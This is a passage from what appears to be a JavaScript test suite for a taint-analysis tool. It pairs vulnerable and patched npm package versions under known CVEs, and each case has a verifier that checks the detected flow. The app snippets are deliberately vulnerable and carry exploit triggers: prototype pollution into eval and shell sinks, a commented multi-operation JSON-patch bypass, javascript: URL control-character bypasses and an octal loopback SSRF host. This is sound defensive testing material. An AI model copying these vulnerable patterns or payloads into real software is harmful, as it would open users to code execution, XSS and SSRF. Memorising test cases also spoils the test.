    appJs: 'const ejs = require("ejs"); Object.prototype.escapeFunction = process.argv[2]; Object.prototype.client = true; ejs.render("<p><%= name %></p>", { name: "world" }, {});',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' &&
        f.sink.location && f.sink.location.file === 'node_modules/ejs/lib/ejs.js' &&
        Array.isArray(f.via) && f.via.some(v => v.kind === 'prototype-pollution' && v.target === 'Object.prototype' && v.property === 'escapeFunction')
      );
      return hit ? null : 'expected code sink flow via Object.prototype.escapeFunction in ejs 3.1.9 (CVE-2024-33883)';
    },
  },
  {
    id: 'cve-node-ejs-3.1.10-proto-patch',
    mode: 'node-cjs',
    pkgName: 'ejs',
    pkgJson: { name: 'ejs', version: '3.1.10', main: './lib/ejs.js' },
    pkgFiles: {
      'lib/ejs.js': 'cve-ab/ejs-3.1.10.js',
      'lib/utils.js': 'cve-ab/ejs-3.1.10-utils.js',
    },
    appJs: 'const ejs = require("ejs"); Object.prototype.escapeFunction = process.argv[2]; Object.prototype.client = true; ejs.render("<p><%= name %></p>", { name: "world" }, {});',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hasOwn = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/ejs/lib/ejs.js' &&
        c.callee && c.callee.methodName === 'hasOwnOnlyObject'
      );
      const compiled = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/ejs/lib/ejs.js' &&
        c.resolved && c.resolved.effect && c.resolved.effect.kind === 'code-eval' &&
        c.resolved.effect.form === 'function-ctor'
      );
      return (hasOwn && compiled) ? null : 'ejs 3.1.10 did not reach hasOwnOnlyObject + Function compilation (vacuous)';
    },
  },
  // 54. Node CJS fast-json-patch 3.0.0-1 vs 3.1.1 — CVE-2021-23383 (constructor/prototype pollution on single add + V8-verified multi-op copy/move incomplete-fix bypass in 3.1.1)
  {
    id: 'cve-node-fast-json-patch-3.0.0-1-vuln',
    mode: 'node-cjs',
    pkgName: 'fast-json-patch',
    pkgJson: { name: 'fast-json-patch', version: '3.0.0-1', main: './commonjs/core.js' },
    pkgFiles: {
      'commonjs/core.js': 'cve-ab/fast-json-patch-3.0.0-1.js',
      'commonjs/helpers.js': 'cve-ab/fast-json-patch-3.0.0-1-helpers.js',
    },
    appJs: 'const cp = require("node:child_process"); const fjp = require("fast-json-patch"); fjp.applyPatch({}, [{ op: "add", path: process.argv[2], value: process.argv[3] }]); const cfg = {}; if (cfg.shellCmd) cp.execSync(cfg.shellCmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' &&
        f.sink.location && f.sink.location.file === 'app.js' &&
        Array.isArray(f.via) && f.via.some(v =>
          v.kind === 'prototype-pollution' &&
          v.target === 'Object.prototype' &&
          Array.isArray(v.keyPath) && v.keyPath.join('.') === 'constructor.prototype'
        )
      );
      return hit ? null : 'expected command sink flow via constructor.prototype pollution in fast-json-patch 3.0.0-1 (CVE-2021-23383)';
    },
  },
  {
    id: 'cve-node-fast-json-patch-3.1.1-patch',
    mode: 'node-cjs',
    pkgName: 'fast-json-patch',
    pkgJson: { name: 'fast-json-patch', version: '3.1.1', main: './commonjs/core.js' },
    pkgFiles: {
      'commonjs/core.js': 'cve-ab/fast-json-patch-3.1.1.js',
      'commonjs/helpers.js': 'cve-ab/fast-json-patch-3.1.1-helpers.js',
    },
    appJs: 'const cp = require("node:child_process"); const fjp = require("fast-json-patch"); fjp.applyPatch({}, [{ op: "add", path: process.argv[2], value: process.argv[3] }]); const cfg = {}; if (cfg.shellCmd) cp.execSync(cfg.shellCmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const unescapeHit = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/fast-json-patch/commonjs/core.js' &&
        c.callee && c.callee.methodName === 'unescapePathComponent'
      );
      const opCallHit = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/fast-json-patch/commonjs/core.js' &&
        c.callee && c.callee.methodName === 'call'
      );
      return (unescapeHit && opCallHit) ? null : 'fast-json-patch 3.1.1 did not reach unescapePathComponent + objOps.add.call (vacuous)';
    },
  },
  {
    id: 'cve-node-fast-json-patch-3.1.1-multiop-bypass',
    mode: 'node-cjs',
    pkgName: 'fast-json-patch',
    pkgJson: { name: 'fast-json-patch', version: '3.1.1', main: './commonjs/core.js' },
    pkgFiles: {
      'commonjs/core.js': 'cve-ab/fast-json-patch-3.1.1.js',
      'commonjs/helpers.js': 'cve-ab/fast-json-patch-3.1.1-helpers.js',
    },
    // Multi-operation RFC 6902 patch bypasses 3.1.1's `keys[t-1] == 'constructor'` check via move/copy:
    // [{op:'move', from:'/constructor', path:'/c'}, {op:'add', path:'/c/prototype/shellCmd', value:'id'}]
    // (empirically verified in V8 oracle-cve-fast-json-patch).
    appJs: 'const cp = require("node:child_process"); const fjp = require("fast-json-patch"); fjp.applyPatch({}, JSON.parse(process.argv[2])); const cfg = {}; if (cfg.shellCmd) cp.execSync(cfg.shellCmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const cmdHit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      const fnHijack = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' &&
        f.sink.location && f.sink.location.file === 'node_modules/fast-json-patch/commonjs/core.js'
      );
      return (cmdHit && fnHijack) ? null : 'expected both command sink (Object.prototype) and Function.prototype.call hijack on multi-op fast-json-patch 3.1.1';
    },
  },
  // 55. Node CJS squirrelly 8.0.8 vs 9.0.0 — CVE-2021-32819 (Express renderFile settings['view options'] RCE via new Function)
  {
    id: 'cve-node-squirrelly-8.0.8-vuln',
    mode: 'node-cjs',
    pkgName: 'squirrelly',
    bundle: 'cve-ab/squirrelly-8.0.8.js',
    appJs: 'const Sqrl = require("squirrelly"); Sqrl.renderFile("views/index.sqrl", { name: "world", settings: { "view options": { defaultFilter: process.argv[2] } } }, function() {});',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' &&
        f.sink.location && f.sink.location.file === 'node_modules/squirrelly/index.js'
      );
      return hit ? null : 'expected code sink flow into Squirrelly 8.0.8 new Function compilation (CVE-2021-32819)';
    },
  },
  {
    id: 'cve-node-squirrelly-9.0.0-patch',
    mode: 'node-cjs',
    pkgName: 'squirrelly',
    bundle: 'cve-ab/squirrelly-9.0.0.js',
    appJs: 'const Sqrl = require("squirrelly"); Sqrl.renderFile("views/index.sqrl", { name: "world", settings: { "view options": { defaultFilter: process.argv[2] } } }, function() {});',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const compiled = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/squirrelly/index.js' &&
        c.resolved && c.resolved.effect && c.resolved.effect.kind === 'code-eval' &&
        c.resolved.effect.form === 'function-ctor'
      );
      return compiled ? null : 'squirrelly 9.0.0 did not reach Function compilation (vacuous)';
    },
  },
  // 56. Node CJS sanitize-filename 1.6.3 + truncate-utf8-bytes 1.0.2 + utf8-byte-length 1.0.4
  // (3-package CJS chain with Function.prototype.bind + UTF-8 surrogate loop: safe for HTML/URL, still vulnerable for shell command)
  {
    id: 'cve-node-sanitize-filename-1.6.3-html-safe',
    mode: 'node-cjs',
    pkgName: 'sanitize-filename',
    bundle: 'cve-ab/sanitize-filename-1.6.3.js',
    deps: { 'utf8-byte-length': 'cve-ab/utf8-byte-length-1.0.4.js' },
    depFiles: { 'node_modules/truncate-utf8-bytes/truncate.js': 'cve-ab/truncate-utf8-bytes-1.0.2.js' },
    extraFiles: {
      'node_modules/truncate-utf8-bytes/index.js': '"use strict"; var truncate = require("./truncate"); var getLength = require("utf8-byte-length"); module.exports = truncate.bind(null, getLength);',
    },
    appJs: 'const http = require("http"); const sanitize = require("sanitize-filename"); http.createServer((req, res) => { const f = sanitize(req.url); res.end("<b>" + f + "</b>"); });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const truncHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/sanitize-filename/index.js' && c.callee && c.callee.calleeName === 'truncate');
      const endHit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'end');
      return (truncHit && endHit) ? null : 'sanitize-filename 1.6.3 did not run truncate + res.end (vacuous)';
    },
  },
  {
    id: 'cve-node-sanitize-filename-1.6.3-raw-html-vuln',
    mode: 'node-cjs',
    pkgName: 'sanitize-filename',
    bundle: 'cve-ab/sanitize-filename-1.6.3.js',
    deps: { 'utf8-byte-length': 'cve-ab/utf8-byte-length-1.0.4.js' },
    depFiles: { 'node_modules/truncate-utf8-bytes/truncate.js': 'cve-ab/truncate-utf8-bytes-1.0.2.js' },
    extraFiles: {
      'node_modules/truncate-utf8-bytes/index.js': '"use strict"; var truncate = require("./truncate"); var getLength = require("utf8-byte-length"); module.exports = truncate.bind(null, getLength);',
    },
    appJs: 'const http = require("http"); require("sanitize-filename"); http.createServer((req, res) => { res.end("<b>" + req.url + "</b>"); });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'html' && f.sink.location && f.sink.location.file === 'app.js');
      return hit ? null : 'expected html sink flow on unsanitized req.url';
    },
  },
  {
    id: 'cve-node-sanitize-filename-1.6.3-cmd-vuln',
    mode: 'node-cjs',
    pkgName: 'sanitize-filename',
    bundle: 'cve-ab/sanitize-filename-1.6.3.js',
    deps: { 'utf8-byte-length': 'cve-ab/utf8-byte-length-1.0.4.js' },
    depFiles: { 'node_modules/truncate-utf8-bytes/truncate.js': 'cve-ab/truncate-utf8-bytes-1.0.2.js' },
    extraFiles: {
      'node_modules/truncate-utf8-bytes/index.js': '"use strict"; var truncate = require("./truncate"); var getLength = require("utf8-byte-length"); module.exports = truncate.bind(null, getLength);',
    },
    // sanitize-filename does not strip shell metacharacters `$(...)` / `;` / `&` (V8-verified).
    appJs: 'const cp = require("node:child_process"); const sanitize = require("sanitize-filename"); cp.execSync("ls " + sanitize(process.argv[2]));',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js');
      return hit ? null : 'expected command sink flow through sanitize-filename 1.6.3 (shell metacharacters preserved)';
    },
  },
  // 57. Node CJS url-parse 1.5.7 vs 1.5.10 — CVE-2022-0691 (leading C0 control-character protocol/hostname guard bypass)
  {
    id: 'cve-node-url-parse-1.5.7-vuln',
    mode: 'node-cjs',
    pkgName: 'url-parse',
    bundle: 'cve-ab/url-parse-1.5.7.js',
    deps: {
      'requires-port': 'cve-ab/requires-port-1.0.0.js',
      'querystringify': 'cve-ab/querystringify-2.2.0.js',
    },
    appJs: 'const http = require("http"); const URLParse = require("url-parse"); const raw = "\\x01javascript:alert(" + process.argv[2]; const u = new URLParse(raw, "https://trusted.example"); if (u.protocol === "https:" && u.hostname === "trusted.example") { http.get(raw); }',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'url' && f.sink.location && f.sink.location.file === 'app.js');
      const opaque = trace.assumptions.filter(a => a.reason === 'opaque-call').length;
      if (!hit) return 'expected url sink flow via url-parse 1.5.7 leading C0 control bypass (CVE-2022-0691)';
      return opaque === 0 ? null : 'unexpected opaque calls in url-parse 1.5.7: ' + opaque;
    },
  },
  {
    id: 'cve-node-url-parse-1.5.10-patch',
    mode: 'node-cjs',
    pkgName: 'url-parse',
    bundle: 'cve-ab/url-parse-1.5.10.js',
    deps: {
      'requires-port': 'cve-ab/requires-port-1.0.0.js',
      'querystringify': 'cve-ab/querystringify-2.2.0.js',
    },
    appJs: 'const http = require("http"); const URLParse = require("url-parse"); const raw = "\\x01javascript:alert(" + process.argv[2]; const u = new URLParse(raw, "https://trusted.example"); if (u.protocol === "https:" && u.hostname === "trusted.example") { http.get(raw); }',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const extracted = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/url-parse/index.js' &&
        c.callee && c.callee.calleeName === 'extractProtocol'
      );
      const opaque = trace.assumptions.filter(a => a.reason === 'opaque-call').length;
      if (!extracted) return 'url-parse 1.5.10 did not invoke extractProtocol (vacuous)';
      return opaque === 0 ? null : 'unexpected opaque calls in url-parse 1.5.10: ' + opaque;
    },
  },
  {
    id: 'cve-node-url-parse-1.5.7-nobase-vuln',
    mode: 'node-cjs',
    pkgName: 'url-parse',
    bundle: 'cve-ab/url-parse-1.5.7.js',
    deps: {
      'requires-port': 'cve-ab/requires-port-1.0.0.js',
      'querystringify': 'cve-ab/querystringify-2.2.0.js',
    },
    appJs: 'const http = require("http"); const URLParse = require("url-parse"); const raw = "\\x01javascript:alert(" + process.argv[2]; const u = new URLParse(raw, {}); if (u.protocol === "" || u.protocol === "https:") { http.get(u.href); }',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'url' && f.sink.location && f.sink.location.file === 'app.js');
      return hit ? null : 'expected url sink flow on u.href via url-parse 1.5.7 empty-protocol C0 bypass';
    },
  },
  {
    id: 'cve-node-url-parse-1.5.10-nobase-patch',
    mode: 'node-cjs',
    pkgName: 'url-parse',
    bundle: 'cve-ab/url-parse-1.5.10.js',
    deps: {
      'requires-port': 'cve-ab/requires-port-1.0.0.js',
      'querystringify': 'cve-ab/querystringify-2.2.0.js',
    },
    appJs: 'const http = require("http"); const URLParse = require("url-parse"); const raw = "\\x01javascript:alert(" + process.argv[2]; const u = new URLParse(raw, {}); if (u.protocol === "" || u.protocol === "https:") { http.get(u.href); }',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const extracted = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/url-parse/index.js' &&
        c.callee && c.callee.calleeName === 'extractProtocol'
      );
      return extracted ? null : 'url-parse 1.5.10 did not invoke extractProtocol (vacuous)';
    },
  },
  // ---------------------------------------------------------------------------
  // #58: Browser UMD `url-parse` 1.5.7 vs 1.5.10 (CVE-2022-0691 DOM-XSS)
  // ---------------------------------------------------------------------------
  {
    id: 'cve-browser-url-parse-1.5.7-vuln',
    bundle: 'cve-ab/url-parse-1.5.7.umd.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var raw = "\\x01javascript:alert(" + location.hash.slice(1); var u = new URLParse(raw, "https://trusted.example"); if (u.protocol === "https:" && u.hostname === "trusted.example") { location.href = raw; }',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'navigation');
      return hit ? null : 'expected navigation sink flow via url-parse 1.5.7 UMD leading C0 control bypass (CVE-2022-0691)';
    },
  },
  {
    id: 'cve-browser-url-parse-1.5.10-patch',
    bundle: 'cve-ab/url-parse-1.5.10.umd.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var raw = "\\x01javascript:alert(" + location.hash.slice(1); var u = new URLParse(raw, "https://trusted.example"); if (u.protocol === "https:" && u.hostname === "trusted.example") { location.href = raw; }',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const parsed = trace.calls.some(c =>
        c.site && c.site.file === 'url-parse-1.5.10.umd.js' &&
        c.callee && c.callee.methodName === 'replace'
      );
      return parsed ? null : 'url-parse 1.5.10 UMD did not execute protocol extraction (vacuous)';
    },
  },
  // ---------------------------------------------------------------------------
  // #59: `ansi_up` 4.0.4 vs 5.0.0 (CVE-2021-3377 HTML attribute quote breakout)
  // ---------------------------------------------------------------------------
  {
    id: 'cve-ansi-up-4.0.4-vuln',
    bundle: 'cve-ab/ansi_up-4.0.4.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var au = new AnsiUp(); document.getElementById("out").innerHTML = "<a href=\\"https://example.com/?q=" + au.escape_txt_for_html(location.hash.slice(1)) + "\\">x</a>";',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'html');
      const opaque = trace.assumptions.filter(a => a.reason === 'opaque-call').length;
      if (!hit) return 'expected html attribute breakout flow in ansi_up 4.0.4 (CVE-2021-3377)';
      return opaque === 0 ? null : 'unexpected opaque calls in ansi_up 4.0.4: ' + opaque;
    },
  },
  {
    id: 'cve-ansi-up-5.0.0-patch',
    bundle: 'cve-ab/ansi_up-5.0.0.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var au = new AnsiUp(); document.getElementById("out").innerHTML = "<a href=\\"https://example.com/?q=" + au.escape_txt_for_html(location.hash.slice(1)) + "\\">x</a>";',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const escaped = trace.calls.some(c =>
        c.site && c.site.file === 'ansi_up-5.0.0.js' &&
        c.callee && c.callee.methodName === 'replace'
      );
      const opaque = trace.assumptions.filter(a => a.reason === 'opaque-call').length;
      if (!escaped) return 'ansi_up 5.0.0 did not invoke escape_txt_for_html replace (vacuous)';
      return opaque === 0 ? null : 'unexpected opaque calls in ansi_up 5.0.0: ' + opaque;
    },
  },
  // ---------------------------------------------------------------------------
  // #60: Node.js `sirv` 3.0.1 vs 3.0.2 (sibling-directory path traversal)
  // ---------------------------------------------------------------------------
  {
    id: 'cve-node-sirv-3.0.1-vuln',
    mode: 'node-cjs',
    pkgName: 'sirv',
    bundle: 'cve-ab/sirv-3.0.1.js',
    deps: {
      '@polka/url': 'cve-ab/polka-url-1.0.0-next.25.js',
      'mrmime': 'cve-ab/mrmime-2.0.1.js',
    },
    depFiles: {
      'node_modules/totalist/sync/index.js': 'cve-ab/totalist-3.0.1-sync.js',
    },
    appJs: 'const http = require("http"); const sirv = require("sirv"); const serve = sirv("/srv/public", { dev: true }); http.createServer((req, res) => { serve(req, res, () => { res.statusCode = 404; res.end("Not found"); }); });',
    expectedMinFlows: 3,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hasReadStream = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'path' && f.sink.prop === 'createReadStream.arg0' &&
        f.sink.location && f.sink.location.file === 'node_modules/sirv/index.js'
      );
      return hasReadStream ? null : 'expected path traversal flow into fs.createReadStream in sirv 3.0.1';
    },
  },
  {
    id: 'cve-node-sirv-3.0.2-patch',
    mode: 'node-cjs',
    pkgName: 'sirv',
    bundle: 'cve-ab/sirv-3.0.2.js',
    deps: {
      '@polka/url': 'cve-ab/polka-url-1.0.0-next.25.js',
      'mrmime': 'cve-ab/mrmime-2.0.1.js',
    },
    depFiles: {
      'node_modules/totalist/sync/index.js': 'cve-ab/totalist-3.0.1-sync.js',
    },
    appJs: 'const http = require("http"); const sirv = require("sirv"); const serve = sirv("/srv/public", { dev: true }); http.createServer((req, res) => { serve(req, res, () => { res.statusCode = 404; res.end("Not found"); }); });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const checked = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/sirv/index.js' &&
        c.callee && c.callee.methodName === 'startsWith'
      );
      const readCalled = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/sirv/index.js' &&
        c.callee && c.callee.methodName === 'createReadStream'
      );
      if (!checked) return 'sirv 3.0.2 did not execute viaLocal startsWith containment check (vacuous)';
      return readCalled ? null : 'sirv 3.0.2 did not reach fs.createReadStream inside guarded branch (vacuous)';
    },
  },
  // ---------------------------------------------------------------------------
  // #61: Browser `urijs` 1.19.8 vs 1.19.11 (47KB minified, CVE-2022-0613/0624)
  // ---------------------------------------------------------------------------
  {
    id: 'cve-browser-urijs-1.19.8-vuln',
    bundle: 'cve-ab/urijs-1.19.8.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var raw = "\\x01javascript:alert(" + location.hash.slice(1); var u = URI(raw); if (u.protocol() === "" || u.protocol() === "https") { location.href = raw; }',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'navigation');
      const opaque = trace.assumptions.filter(a => a.reason === 'opaque-call').length;
      if (!hit) return 'expected navigation sink flow via urijs 1.19.8 leading C0 control bypass (CVE-2022-0613)';
      return opaque === 0 ? null : 'unexpected opaque calls in urijs 1.19.8: ' + opaque;
    },
  },
  {
    id: 'cve-browser-urijs-1.19.11-patch',
    bundle: 'cve-ab/urijs-1.19.11.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var raw = "\\x01javascript:alert(" + location.hash.slice(1); var u = URI(raw); if (u.protocol() === "" || u.protocol() === "https") { location.href = raw; }',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const parsed = trace.calls.some(c =>
        c.site && c.site.file === 'urijs-1.19.11.min.js' &&
        c.callee && c.callee.methodName === 'replace'
      );
      const opaque = trace.assumptions.filter(a => a.reason === 'opaque-call').length;
      if (!parsed) return 'urijs 1.19.11 did not execute URI.parse regex stripping (vacuous)';
      return opaque === 0 ? null : 'unexpected opaque calls in urijs 1.19.11: ' + opaque;
    },
  },
  // ---------------------------------------------------------------------------
  // #62: Node `systeminformation` 5.2.6 vs 5.3.1 (CVE-2021-21315, OS Command Injection)
  // ---------------------------------------------------------------------------
  {
    id: 'cve-node-systeminformation-5.2.6-vuln',
    mode: 'node-cjs',
    pkgName: 'systeminformation',
    pkgJson: { name: 'systeminformation', main: 'lib/internet.js' },
    pkgFiles: {
      'lib/internet.js': 'cve-ab/systeminformation-5.2.6-internet.js',
      'lib/util.js': 'cve-ab/systeminformation-5.2.6-util.js',
    },
    appJs: 'const si = require("systeminformation"); si.inetChecksite([process.argv[2]]);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.prop === 'exec.arg0' &&
        f.sink.location && f.sink.location.file === 'node_modules/systeminformation/lib/internet.js'
      );
      return hit ? null : 'expected OS command injection flow into child_process.exec in systeminformation 5.2.6';
    },
  },
  {
    id: 'cve-node-systeminformation-5.3.1-patch',
    mode: 'node-cjs',
    pkgName: 'systeminformation',
    pkgJson: { name: 'systeminformation', main: 'lib/internet.js' },
    pkgFiles: {
      'lib/internet.js': 'cve-ab/systeminformation-5.3.1-internet.js',
      'lib/util.js': 'cve-ab/systeminformation-5.3.1-util.js',
    },
    appJs: 'const si = require("systeminformation"); si.inetChecksite([process.argv[2]]);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const called = trace.calls.some(c =>
        c.callee && c.callee.methodName === 'inetChecksite'
      );
      const checkedInLib = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/systeminformation/lib/internet.js'
      );
      if (!called || !checkedInLib) {
        return 'systeminformation 5.3.1 did not execute inetChecksite body (vacuous)';
      }
      return null;
    },
  },
  // ---------------------------------------------------------------------------
  // #63: Node `ip` 2.0.0 vs 2.0.1 (CVE-2023-42282, SSRF IP-Filter Bypass)
  // ---------------------------------------------------------------------------
  {
    id: 'cve-node-ip-2.0.0-vuln',
    mode: 'node-cjs',
    pkgName: 'ip',
    bundle: 'cve-ab/ip-2.0.0.js',
    appJs: 'const ip = require("ip"); const http = require("http"); const host = "0177.0.0." + process.argv[2]; if (ip.isPublic(host)) { http.get("http://" + host + "/admin"); }',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'url' && f.sink.prop === 'get.arg0'
      );
      return hit ? null : 'expected SSRF flow into http.get via ip 2.0.0 octal loopback bypass (CVE-2023-42282)';
    },
  },
  {
    id: 'cve-node-ip-2.0.1-patch',
    mode: 'node-cjs',
    pkgName: 'ip',
    bundle: 'cve-ab/ip-2.0.1.js',
    appJs: 'const ip = require("ip"); const http = require("http"); const host = "0177.0.0." + process.argv[2]; if (ip.isPublic(host)) { http.get("http://" + host + "/admin"); }',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const checked = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/ip/index.js' &&
        c.callee && (c.callee.methodName === 'isPrivate' || c.callee.methodName === 'test')
      );
      return checked ? null : 'ip 2.0.1 did not execute isPrivate validation logic (vacuous)';
    },
  },
  // ---------------------------------------------------------------------------
  // #64: Browser `validator` 13.15.15 vs 13.15.20 (92KB minified, CVE-2025-56200)
  // ---------------------------------------------------------------------------
  {
    id: 'cve-browser-validator-13.15.15-vuln',
    bundle: 'cve-ab/validator-13.15.15.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var u = "javascript:alert(" + location.hash.slice(1) + ")@example.com"; if (validator.isURL(u)) { location.href = u; }',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'navigation');
      return hit ? null : 'expected navigation XSS flow via validator 13.15.15 split("://") bypass (CVE-2025-56200)';
    },
  },
  {
    id: 'cve-browser-validator-13.15.20-patch',
    bundle: 'cve-ab/validator-13.15.20.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var u = "javascript:alert(" + location.hash.slice(1) + ")@example.com"; if (validator.isURL(u)) { location.href = u; }',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const matched = trace.calls.some(c =>
        c.site && c.site.file === 'validator-13.15.20.min.js' &&
        c.callee && c.callee.methodName === 'match'
      );
      return matched ? null : 'validator 13.15.20 did not execute protocol regex match inside isURL (vacuous)';
    },
  },
  // ---------------------------------------------------------------------------
  // #65: Node Express `send` 0.18.0 vs 0.19.0 (18 real npm deps, CVE-2024-43799)
  // ---------------------------------------------------------------------------
  {
    id: 'cve-node-send-0.18.0-vuln',
    mode: 'node-cjs',
    pkgName: 'send',
    bundle: 'cve-ab/send-0.18.0.js',
    depDirs: {
      'node_modules': 'cve-ab/send-deps',
    },
    appJs: 'const http = require("http"); const send = require("send"); http.createServer((req, res) => { send(req, req.url, { root: "/srv/public" }).pipe(res); });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'end.arg0' &&
        f.sink.location && f.sink.location.file === 'node_modules/send/index.js'
      );
      return hit ? null : 'expected Node SSR HTML XSS flow in send 0.18.0 redirect <a href> (CVE-2024-43799)';
    },
  },
  {
    id: 'cve-node-send-0.19.0-patch',
    mode: 'node-cjs',
    pkgName: 'send',
    bundle: 'cve-ab/send-0.19.0.js',
    depDirs: {
      'node_modules': 'cve-ab/send-deps',
    },
    appJs: 'const http = require("http"); const send = require("send"); http.createServer((req, res) => { send(req, req.url, { root: "/srv/public" }).pipe(res); });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const ended = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/send/index.js' &&
        c.callee && c.callee.methodName === 'end'
      );
      const streamed = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/send/index.js' &&
        c.callee && c.callee.methodName === 'createReadStream'
      );
      if (!ended) return 'send 0.19.0 did not reach res.end(doc) inside redirect() (vacuous)';
      return streamed ? null : 'send 0.19.0 did not reach fs.createReadStream inside sendFile() (vacuous)';
    },
  },
  // ---------------------------------------------------------------------------
  // #66: Node Express `serve-static` 1.15.0 vs 1.16.0 (20 real npm deps, CVE-2024-43800)
  // ---------------------------------------------------------------------------
  {
    id: 'cve-node-serve-static-1.15.0-vuln',
    mode: 'node-cjs',
    pkgName: 'serve-static',
    bundle: 'cve-ab/serve-static-1.15.0.js',
    deps: {
      send: 'cve-ab/send-0.19.0.js',
      parseurl: 'cve-ab/parseurl-1.3.3.js',
    },
    depDirs: {
      'node_modules': 'cve-ab/send-deps',
